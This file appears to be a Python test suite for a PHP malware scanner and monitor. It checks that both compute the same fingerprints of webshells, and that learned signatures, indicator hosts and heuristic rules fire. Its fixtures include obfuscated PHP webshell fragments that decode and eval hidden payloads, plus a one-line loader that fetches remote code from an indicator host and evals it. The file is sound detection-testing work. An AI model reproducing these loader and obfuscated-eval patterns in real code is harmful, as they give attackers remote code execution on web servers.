"""The monitor and the scanner must agree on what a learned fingerprint matches.

LearnedSignatures::shape() in PHP and learned_shape() in monitor.py are two
copies of one function. If they drift, the scanner finds a renamed shell and
the real-time monitor lets the next one through. This runs both on the same
bytes and compares, then checks the monitor matches from a learned file.
"""
import os
import sys
import json
import shutil
import hashlib
import tempfile
import subprocess
import importlib.util

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.dirname(HERE)
DAEMON = os.path.join(REPO, 'backend', 'daemon', 'monitor.py')
fails = 0


def ok(cond, what):
    global fails
    print(('  ok   ' if cond else '  FAIL ') + what)
    if not cond:
        fails += 1


tmp = tempfile.mkdtemp()
os.environ.setdefault('SG_ROOT', tmp)
os.environ['SG_LEARNED_FILE'] = os.path.join(tmp, 'learned.json')
spec = importlib.util.spec_from_file_location('sg_monitor_learned', DAEMON)
mon = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mon)

php = os.environ.get('PHP_BIN') or shutil.which('php') or os.path.join(REPO, 'php', 'php.exe')

samples = [
    b"<?php\n$kaXb='ex'.'it';$GjSb='st'.'r'.'_repla'.'ce';$zipq='su'.'bstr';$gyDa='gzuncompr'.'ess';$MUCd='file_'.'get'.'_content'.'s';eval($gyDa($GjSb('xnrkhlcgif','>',$GjSb('zcmxwubhjv','<',$zipq($MUCd( __FILE__ ),-10442)))));$kaXb(0);\n?>\n\x00\x9c\xff tail",
    b'<?php goto PNbTf; Dj3gG: $JDEHm .= "\\67\\x34\\x37"; goto G2QCX; CADRF: $JDEHm .= "\\141\\x32"; $\xe9t\xe9 = 1;',
    b"<?php\n// comment with 'quote\n$a = \"esc \\\" aped\" . 'x\\'y' . 12345;\n  \t$b\t=\r\n 7;",
    b"no php at all, just ?> and text",
    bytes(range(256)) * 4,
]
for i, s in enumerate(samples):
    src = os.path.join(tmp, 's%d.bin' % i)
    with open(src, 'wb') as fh:
        fh.write(s)
    code = ("require '%s'; echo bin2hex(LearnedSignatures::shape(file_get_contents($argv[1])));"
            % os.path.join(REPO, 'backend', 'lib', 'LearnedSignatures.php').replace('\\', '/'))
    try:
        out = subprocess.run([php, '-d', 'display_errors=stderr', '-r',
                              "define('SG_ROOT','%s'); define('SCAN_MAX_SIZE', 52428800);" % tmp.replace('\\', '/')
                              + code, src],
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60).stdout.decode().strip()
    except (OSError, subprocess.SubprocessError) as e:
        out = 'php failed: %s' % e
    ok(out == mon.learned_shape(s).hex(), 'shape agrees between PHP and the monitor, sample %d' % i)

# Matching from a learned file, as the scanner writes it.
shell = samples[0]
renamed = shell.replace(b'$kaXb', b'$ZzZz').replace(b'$GjSb', b'$Q1').replace(b'tail', b'other payload')
loader = b"<?php $h = 'www-data.sbs'; $c = curl_exec($x); EvaL(\"?>\" . $c);"
rows = [
    {'kind': 'exact', 'value': hashlib.sha256(shell).hexdigest(), 'from': 'X.webshell'},
    {'kind': 'variant', 'value': hashlib.sha256(mon.learned_shape(shell)).hexdigest(), 'from': 'X.webshell'},
    {'kind': 'ioc', 'value': 'www-data.sbs', 'from': 'SG.WP.remote_code_loader'},
]
with open(os.environ['SG_LEARNED_FILE'], 'w') as fh:
    json.dump(rows, fh)
mon.LEARNED_FILE = os.environ['SG_LEARNED_FILE']

ok(mon.learned_match(shell) == ('SG.Learned.exact.X.webshell', 'medium'), 'monitor: identical copy matched exactly')
ok((mon.learned_match(renamed) or ('',))[0].startswith('SG.Learned.variant.'), 'monitor: renamed copy matched as a variant')
ok((mon.learned_match(b"<?php $u='https://www-data.sbs/a.php';") or ('',))[0].startswith('SG.Learned.ioc.'),
   'monitor: a file talking to the learned server is matched')
ok(mon.learned_match(b"<?php echo 'hello world'; // nothing learned looks like this") is None,
   'monitor: clean code is not matched')
ok(mon.learned_match(b"<?php $u = 'not-www-data.sbs.example';") is None,
   'monitor: a host that merely contains the learned one is not matched')

for name, sev, *_ in mon.HEUR[:5]:
    ok(sev == 'critical', 'monitor carries %s as critical' % name)
ok(mon.heuristic('/home/a/public_html/x.php', loader) == ('remote_code_loader', 'critical'),
   'monitor: the remote loader rule fires')
ok(mon.interesting('/home/a/public_html/s.com/wp-content/im789b2a/b03'),
   'monitor: extensionless files in the random folders are opened')

shutil.rmtree(tmp, ignore_errors=True)
print('%d failure(s)' % fails)
sys.exit(1 if fails else 0)
